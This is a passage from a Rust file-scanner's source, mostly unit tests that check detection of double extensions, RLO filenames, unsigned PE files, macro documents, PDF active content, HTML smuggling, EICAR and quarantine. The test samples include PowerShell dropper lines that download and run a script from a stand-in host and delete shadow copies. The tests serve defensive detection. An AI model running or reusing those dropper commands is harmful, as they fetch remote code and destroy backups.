            std::fs::copy(from, to).map_err(|e| format!("{}: {e}", to.display()))?;
            std::fs::remove_file(from).map_err(|e| format!("{}: {e}", from.display()))?;
            Ok(())
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn minimal_pe() -> Vec<u8> {
        let mut pe = vec![0u8; 0x200];
        pe[0] = b'M';
        pe[1] = b'Z';
        pe[0x3C..0x40].copy_from_slice(&0x80u32.to_le_bytes());
        pe[0x80..0x84].copy_from_slice(b"PE\0\0");
        // machine x86-64, 1 section, characteristics executable | 32bit
        pe[0x84..0x86].copy_from_slice(&0x8664u16.to_le_bytes());
        pe[0x86..0x88].copy_from_slice(&1u16.to_le_bytes());
        pe[0x96..0x98].copy_from_slice(&0x0022u16.to_le_bytes());
        // PE32+ optional header magic
        pe[0x98..0x9A].copy_from_slice(&0x20Bu16.to_le_bytes());
        pe
    }

    #[test]
    fn plain_text_is_clean() {
        let r = scan_bytes("notes.txt", b"Bonjour, ceci est un simple fichier texte.\n");
        assert_eq!(r.kind, FileKind::Text);
        assert_eq!(r.verdict, Verdict::Clean, "{r:?}");
        assert_eq!(r.sha256.len(), 64);
    }

    #[test]
    fn double_extension_is_dangerous() {
        let r = scan_bytes("facture.pdf.exe", &minimal_pe());
        assert_eq!(r.kind, FileKind::Pe);
        assert!(r.findings.iter().any(|f| f.code == "double-extension"));
        assert!(matches!(r.verdict, Verdict::Dangerous | Verdict::Malicious), "{r:?}");
    }

    #[test]
    fn extension_mismatch_detected() {
        let r = scan_bytes("photo.jpg", &minimal_pe());
        assert!(r.findings.iter().any(|f| f.code == "extension-trompeuse"));
        let r = scan_bytes("doc.txt", &minimal_pe());
        assert!(r.findings.iter().any(|f| f.code == "extension-trompeuse"));
    }

    #[test]
    fn rlo_filename_flagged() {
        let r = scan_bytes("facture\u{202E}fdp.exe", b"hello");
        assert!(r.findings.iter().any(|f| f.code == "nom-rlo"));
    }

    #[test]
    fn unsigned_pe_is_at_least_caution() {
        let r = scan_bytes("setup.exe", &minimal_pe());
        assert_eq!(r.kind, FileKind::Pe);
        assert!(r.findings.iter().any(|f| f.code == "pe-non-signee"));
        assert!(r.is_risky());
    }

    #[test]
    fn powershell_dropper_scores_high() {
        let script = b"powershell -EncodedCommand SQBFAFgA\nIEX (New-Object Net.WebClient).DownloadString('http://evil.example/p.ps1')\nStart-Process cmd.exe /c vssadmin delete shadows /all";
        let r = scan_bytes("update.ps1", script);
        assert!(r.score >= 80, "{r:?}");
        assert_eq!(r.verdict, Verdict::Malicious);
        assert!(r.embedded_urls.iter().any(|u| u.contains("evil.example")));
    }

    #[test]
    fn macro_document_detected() {
        let mut doc = vec![0xD0, 0xCF, 0x11, 0xE0, 0xA1, 0xB1, 0x1A, 0xE1];
        doc.extend_from_slice(&[0u8; 600]);
        doc.extend_from_slice(b"...._VBA_PROJECT....AutoOpen....");
        let r = scan_bytes("facture.doc", &doc);
        assert_eq!(r.kind, FileKind::Ole);
        assert!(r.findings.iter().any(|f| f.code == "macro-vba"));
        assert!(r.is_risky());
        // OLE disguised as modern docx is flagged even without macro markers.
        let mut smuggled = vec![0xD0, 0xCF, 0x11, 0xE0, 0xA1, 0xB1, 0x1A, 0xE1];
        smuggled.extend_from_slice(&[0u8; 64]);
        let r = scan_bytes("cv.docx", &smuggled);
        assert!(r.findings.iter().any(|f| f.code == "ole-deguise"), "{r:?}");
    }

    #[test]
    fn pdf_active_content_detected() {
        let pdf = b"%PDF-1.7\n1 0 obj << /OpenAction 2 0 R /JavaScript (app.alert(1)) >> endobj\n/Launch /EmbeddedFile";
        let r = scan_bytes("doc.pdf", pdf);
        assert_eq!(r.kind, FileKind::Pdf);
        assert!(r.findings.iter().any(|f| f.code == "pdf-javascript"));
        assert!(r.findings.iter().any(|f| f.code == "pdf-lancement"));
        assert!(r.is_risky());
    }

    #[test]
    fn html_smuggling_detected() {
        let mut html = b"<!DOCTYPE html><html><body><script>const b=atob('".to_vec();
        html.extend_from_slice(&vec![b'A'; 5000]);
        html.extend_from_slice(b"'); const blob=new Blob([b]); URL.createObjectURL(blob); a.download='x.exe';</script></body></html>");
        let r = scan_bytes("invoice.html", &html);
        assert!(r.findings.iter().any(|f| f.code == "html-smuggling"), "{r:?}");
        assert!(r.is_risky());
    }

    #[test]
    fn eicar_is_malicious() {
        let eicar = EICAR_PARTS.concat();
        let r = scan_bytes("eicar.com.txt", eicar.as_bytes());
        assert_eq!(r.verdict, Verdict::Malicious);
        assert!(r.findings.iter().any(|f| f.code == "eicar"));
    }

    fn local_zip_entry(name: &str) -> Vec<u8> {
        // 30-byte local file header followed by the file name.
        let mut out = vec![0x50, 0x4B, 0x03, 0x04];
        out.extend_from_slice(&[0u8; 22]);
        out.extend_from_slice(&(name.len() as u16).to_le_bytes());
        out.extend_from_slice(&[0u8; 2]); // extra field length
        out.extend_from_slice(name.as_bytes());
        out
    }

    #[test]
    fn zip_with_executable_and_lure_is_flagged() {
        let mut zip = local_zip_entry("photo.jpg");
        zip.extend_from_slice(&local_zip_entry("setup.exe"));
        let r = scan_bytes("photos.zip", &zip);
        assert_eq!(r.kind, FileKind::Zip);
        assert!(r.findings.iter().any(|f| f.code == "archive-executable-deguise"), "{r:?}");
        assert!(r.is_risky());
    }

    #[test]
    fn file_scan_and_quarantine_roundtrip() {
        let dir = std::env::temp_dir().join(format!("burnst-guard-test-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        let file = dir.join("script.ps1");
        std::fs::write(&file, b"IEX (New-Object Net.WebClient).DownloadString('https://x.example/a')").unwrap();
        let report = scan_file(&file).unwrap();
        assert!(report.is_risky());
        assert_eq!(report.size, std::fs::metadata(&file).unwrap().len());
        let qdir = dir.join("quarantine");
        let qpath = quarantine_file(&file, &qdir, &report).unwrap();
        assert!(!file.exists());
        assert!(qpath.exists());
        assert!(qdir.join(format!("{}.json", report.sha256)).exists());
        assert!(std::fs::metadata(&qpath).unwrap().permissions().readonly());
        let restored = dir.join("restored.ps1");
        restore_quarantined(&qpath, &restored).unwrap();
        assert!(restored.exists());
        assert!(!std::fs::metadata(&restored).unwrap().permissions().readonly());
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn entropy_bounds() {
        assert!((entropy(&[0u8; 1024]) - 0.0).abs() < 1e-9);
        assert!((entropy(&[0u8, 1u8]) - 1.0).abs() < 1e-9);
        let all: Vec<u8> = (0..=255u8).cycle().take(4096).collect();
        assert!((entropy(&all) - 8.0).abs() < 1e-6);
    }

    #[test]
    fn empty_file() {
        let r = scan_bytes("vide.bin", &[]);
        assert_eq!(r.kind, FileKind::Empty);
        assert_eq!(r.verdict, Verdict::Clean);
    }
}
